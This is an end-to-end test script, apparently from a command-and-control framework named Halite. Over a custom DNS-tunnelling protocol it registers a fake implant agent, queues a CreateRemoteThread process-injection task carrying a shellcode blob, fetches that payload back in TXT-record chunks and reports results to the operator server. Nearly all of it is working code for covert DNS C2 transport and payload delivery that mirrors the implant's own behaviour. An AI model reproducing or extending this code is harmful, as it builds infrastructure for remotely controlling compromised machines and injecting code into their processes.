# Live end-to-end check against the DEPLOYED server: register a fresh agent
# over DNS, queue an inject task (the real PIC blob), fetch the
# inject-sized response in lock-step, verify integrity, report a large
# result back, and confirm the hub streamed dns_progress events for both
# directions (what the operator client console renders).
require "./src/server" # wire + dns + the HTTP::WebSocket client (via kemal)
require "http/client"
require "socket"

API      = "http://127.0.0.1:3000"
TOKEN    = ENV["HALITE_TOKEN"]? || "fixed-api-key-here"
DNS_HOST = "192.168.1.111"
DNS_PORT = 5350
ZONE     = "example.local"
BLOB     = "/home/valerye/Documents/git_repos/Halite/payloads/payload-4/geode.bin"

DNS_B32 = "abcdefghijklmnopqrstuvwxyz234567"

def b32_encode(src : Bytes) : String
  String.build do |io|
    bitbuf = 0_u32
    bitcount = 0
    src.each do |byte|
      bitbuf = (bitbuf << 8) | byte.to_u32
      bitcount += 8
      while bitcount >= 5
        io << DNS_B32[(bitbuf >> (bitcount - 5)) & 0x1F]
        bitcount -= 5
      end
    end
    io << DNS_B32[(bitbuf << (5 - bitcount)) & 0x1F] if bitcount > 0
  end
end

def b32_decode(chars : String) : Bytes
  decoded = Bytes.new(chars.size)
  o = 0
  bitbuf = 0_u32
  bitcount = 0
  chars.each_char do |c|
    v =
      case c
      when 'a'..'z' then c.ord - 97
      when 'A'..'Z' then c.ord - 65
      when '2'..'7' then c.ord - 50 + 26
      else               0
      end
    bitbuf = (bitbuf << 5) | v.to_u32
    bitcount += 5
    if bitcount >= 8
      decoded[o] = ((bitbuf >> (bitcount - 8)) & 0xFF).to_u8
      o += 1
      bitcount -= 8
    end
  end
  decoded[0, o]
end

def build_query(sid : String, seq : String, data : String, tid : UInt16) : Bytes
  io = IO::Memory.new
  io.write_bytes(tid, IO::ByteFormat::BigEndian)
  io.write_bytes(0x0100_u16, IO::ByteFormat::BigEndian)
  io.write_bytes(1_u16, IO::ByteFormat::BigEndian)
  3.times { io.write_bytes(0_u16, IO::ByteFormat::BigEndian) }
  label = ->(text : String) {
    io.write_byte(text.bytesize.to_u8)
    io << text
  }
  label.call(sid)
  label.call(seq)
  offset = 0
  while offset < data.size
    take = Math.min(63, data.size - offset)
    label.call(data[offset, take])
    offset += take
  end
  ZONE.split('.').each { |part| label.call(part) }
  io.write_byte(0_u8)
  io.write_bytes(16_u16, IO::ByteFormat::BigEndian)
  io.write_bytes(1_u16, IO::ByteFormat::BigEndian)
  io.to_slice
end

def reply_txt(reply : Bytes, tid : UInt16) : String
  raise "reply tid mismatch" unless ((reply[0].to_u16 << 8) | reply[1].to_u16) == tid
  skip = ->(p : Int32) {
    loop do
      len = reply[p].to_i
      p += 1
      if len == 0
        break
      elsif (len & 0xC0) != 0
        p += 1
        break
      end
      p += len
    end
    p
  }
  pos = skip.call(12)
  pos += 4
  pos = skip.call(pos)
  pos += 8
  rdlen = (reply[pos].to_u16 << 8) | reply[pos + 1].to_u16
  pos += 2
  return "" if rdlen == 0
  slen = reply[pos].to_i
  String.new(reply[pos + 1, Math.min(slen, rdlen - 1)])
end

SOCK = UDPSocket.new
SOCK.bind("0.0.0.0", 0)
DEST = Socket::IPAddress.new(DNS_HOST, DNS_PORT)
SOCK.read_timeout = 2.seconds
TID  = Random::Secure.rand(1_u64..0xFFFF_u64).to_u16

# WebSocket event capture: collects the dns_progress hub events the
# exchanges trigger (the operator client console renders exactly these).
API_URI  = URI.parse(API)
WS       = HTTP::WebSocket.new(
             URI.parse("ws://#{API_URI.host}:#{API_URI.port}/api/v1/ws?token=#{TOKEN}"))
WS_QUEUE = Channel(String).new
WS.on_message { |message| WS_QUEUE.send(message) }
spawn { WS.run }
sleep 300.milliseconds

def send_query(datagram : Bytes) : String
  3.times do |attempt|
    SOCK.send(datagram, DEST)
    begin
      message, _addr = SOCK.receive(2048)
      return reply_txt(message.to_slice, TID)
    rescue IO::TimeoutError
      puts "    (no reply within 2s, retry #{attempt + 1}/3)"
    end
  end
  raise "query lost after 3 attempts"
end

def exchange(sid : String, body : Bytes, agent : String? = nil) : Bytes
  stream = b32_encode(body)
  received = String.new
  n_queries = stream.size // 189 + 1
  # Mirror the implant's upload-progress announcement (implant/src/dns.c):
  # a "pu<total>" query carrying the agent id, sent before the first chunk
  # when the request spans at least DNS_PROGRESS_MIN packets.
  if agent && n_queries >= 3
    send_query(build_query(sid, "pu#{n_queries}", agent, TID))
  end
  fetch_from = 0
  (0...n_queries).each do |i|
    off = i * 189
    data = stream[off, Math.min(189, stream.size - off)]
    txt = send_query(build_query(sid, i.to_s, data, TID))
    received += txt
    fetch_from = txt.empty? ? 0 : 1 if i == n_queries - 1
    sleep 25.milliseconds
  end
  k = fetch_from
  n_fetched = 0
  while true
    txt = send_query(build_query(sid, "f#{k}", "", TID))
    received += txt
    n_fetched += 1
    break if txt.size < 189
    k += 1
    sleep 5.milliseconds
  end
  puts "    request chunks: #{n_queries}, fetch queries: #{n_fetched}, response chars: #{received.size}"
  b32_decode(received)
end

def registration_body(hostname : String) : Bytes
  w = Halite::Wire::Writer.new
  w.put_u64 Halite::Wire::CI_PAYLOAD_ID, 3_u64
  inner = Halite::Wire::Writer.new
  inner.put_str Halite::Wire::OS_HOSTNAME, hostname
  inner.put_str Halite::Wire::OS_USERNAME, "localadmin"
  inner.put_str Halite::Wire::OS_NAME, "Windows 11"
  inner.put_str Halite::Wire::OS_ARCH, "x64"
  w.put_tlv Halite::Wire::CI_OS_INFO, inner.to_slice
  Halite::Wire.frame(Halite::Wire::KIND_CHECKIN, w.to_slice)
end

def keyed_body(agent_id : String, key : String, result : JSON::Any? = nil) : Bytes
  w = Halite::Wire::Writer.new
  w.put_str Halite::Wire::CI_AGENT_ID, agent_id
  w.put_str Halite::Wire::CI_KEY, key
  if result
    inner = Halite::Wire::Writer.new
    inner.put_u64 Halite::Wire::RES_TASK_ID, result["task_id"].as_i64.to_u64
    inner.put_u8 Halite::Wire::RES_STATUS,
      result["status"].as_s == "failed" ? Halite::Wire::RESULT_FAILED : Halite::Wire::RESULT_DONE
    inner.put_str Halite::Wire::RES_STDOUT, result["stdout"].as_s
    w.put_tlv Halite::Wire::CI_RESULT, inner.to_slice
  end
  Halite::Wire.frame(Halite::Wire::KIND_CHECKIN, w.to_slice)
end

def parse_task(rec : Bytes)
  id = 0_i64
  type = ""
  path = nil
  pid = 0_u32
  data = nil
  Halite::Wire::Reader.new(rec).each do |tag, val|
    case tag
    when Halite::Wire::TK_TASK_ID then id = Halite::Wire.get_u64(val).to_i64
    when Halite::Wire::TK_TYPE then type = Halite::Wire.task_type_name(Halite::Wire.get_u8(val).to_i) || "?"
    when Halite::Wire::TK_PATH then path = Halite::Wire.str(val)
    when Halite::Wire::TK_PID then pid = Halite::Wire.get_u32(val)
    when Halite::Wire::TK_DATA then data = val
    end
  end
  {id: id, type: type, path: path, pid: pid, data: data}
end

def api(method : String, path : String, body : String? = nil) : HTTP::Client::Response
  uri = URI.parse(API + path)
  headers = HTTP::Headers{"Authorization" => "Bearer #{TOKEN}", "Content-Type" => "application/json"}
  HTTP::Client.exec(method, uri, headers: headers, body: body)
end

# Random session id prefix: server DNS sessions are keyed by (ip, sid) and
# linger for DNS_SESSION_TTL, so a fixed sid would collide across reruns.
RUN  = Random::Secure.hex(3)
SID1 = RUN + "01"
SID2 = RUN + "02"
SID3 = RUN + "03"

puts "== 1. registration check-in over DNS (payload_id=3) =="
reg = Halite::Wire.parse_checkin_reply(exchange(SID1, registration_body("VERIFY-DNS")))
agent_id = reg.agent_id
key = reg.key
raise "no agent id/key issued" if agent_id.nil? || key.nil?
puts "   registered agent #{agent_id}"

puts "== 2. create inject task (payload_id=4) =="
blob = File.open(BLOB, &.gets_to_end).to_slice
puts "   blob on disk: #{blob.size} bytes"
resp = api("POST", "/api/v1/agents/#{agent_id}/tasks",
  %({"type":"inject","args":{"method":"createremotethread","pid":4242,"payload_id":4}}))
raise "task create failed: #{resp.status_code} #{resp.body}" unless resp.status_code == 201
task_id = JSON.parse(resp.body)["task"]["id"].as_i64
puts "   task #{task_id} queued"

puts "== 3. keyed check-in over DNS: fetch the inject-sized response =="
resp_body = exchange(SID2, keyed_body(agent_id, key))
puts "   raw response frame: #{resp_body.size} bytes (base32 #{b32_encode(resp_body).size} chars)"
raise "response exceeds DNS_MAX_RESPONSE" if resp_body.size >= Halite::DNS_MAX_RESPONSE
info = Halite::Wire.parse_checkin_reply(resp_body)
raise "expected 1 task, got #{info.tasks.size}" unless info.tasks.size == 1
task = parse_task(info.tasks.first)
raise "type: #{task[:type]}" unless task[:type] == "inject"
raise "path: #{task[:path]}" unless task[:path] == "createremotethread"
raise "pid: #{task[:pid]}" unless task[:pid] == 4242_u32
data = task[:data]
raise "no TK_DATA" if data.nil?
raise "blob mismatch: #{data.size} vs #{blob.size}" unless data == blob
puts "   task #{task[:id]} delivered intact: blob #{data.size} bytes, matches disk copy"

puts "== 4. report a LARGE result back over DNS (multi-packet upload) =="
# A ~6 KB stdout pushes the request past three packets: the exchange
# announces its packet total (a "pu" query) and the server streams upload
# progress as the chunks arrive.
big_stdout = "P" * 6000
exchange(SID3, keyed_body(agent_id, key,
  JSON::Any.new({"task_id" => JSON::Any.new(task_id), "status" => JSON::Any.new("done"),
                 "stdout" => JSON::Any.new(big_stdout)})), agent_id)
sleep 300.milliseconds
done = JSON.parse(api("GET", "/api/v1/tasks/#{task_id}").body)["task"]
puts "   task status now: #{done["status"]}"
raise "task not completed" unless done["status"] == "done"

puts "== 5. hub dns_progress events (what the client console renders) =="
# Drain the WebSocket queue: one 300ms window without messages ends it.
events = [] of JSON::Any
loop do
  timer = Channel(Nil).new
  spawn do
    sleep 300.milliseconds
    timer.send(nil)
  end
  select
  when msg = WS_QUEUE.receive
    events << JSON.parse(msg)
  when timer.receive
    break
  end
end
progress = events.select { |e| e["type"]?.try &.as_s? == "dns_progress" }
mine = ->(direction : String) {
  progress.select { |e|
    e["direction"]?.try &.as_s? == direction &&
    e["agent_id"]?.try &.as_s? == agent_id
  }
}
uploads = mine.call("upload")
fetches = mine.call("fetch")
raise "no upload progress events for the test agent" if uploads.empty?
raise "no fetch progress events for the test agent" if fetches.empty?
u_first, u_last = uploads.first, uploads.last
f_first, f_last = fetches.first, fetches.last
puts "   upload:   #{uploads.size} events, #{u_first["done"]}/#{u_first["total"]} ... #{u_last["done"]}/#{u_last["total"]}"
puts "   fetch:    #{fetches.size} events, #{f_first["done"]}/#{f_first["total"]} ... #{f_last["done"]}/#{f_last["total"]}"
raise "upload progress never reached 100%" unless u_last["done"].as_i64 == u_last["total"].as_i64
raise "fetch progress never reached 100%" unless f_last["done"].as_i64 == f_last["total"].as_i64

api("DELETE", "/api/v1/agents/#{agent_id}") # clean up the test agent
puts "PASS"
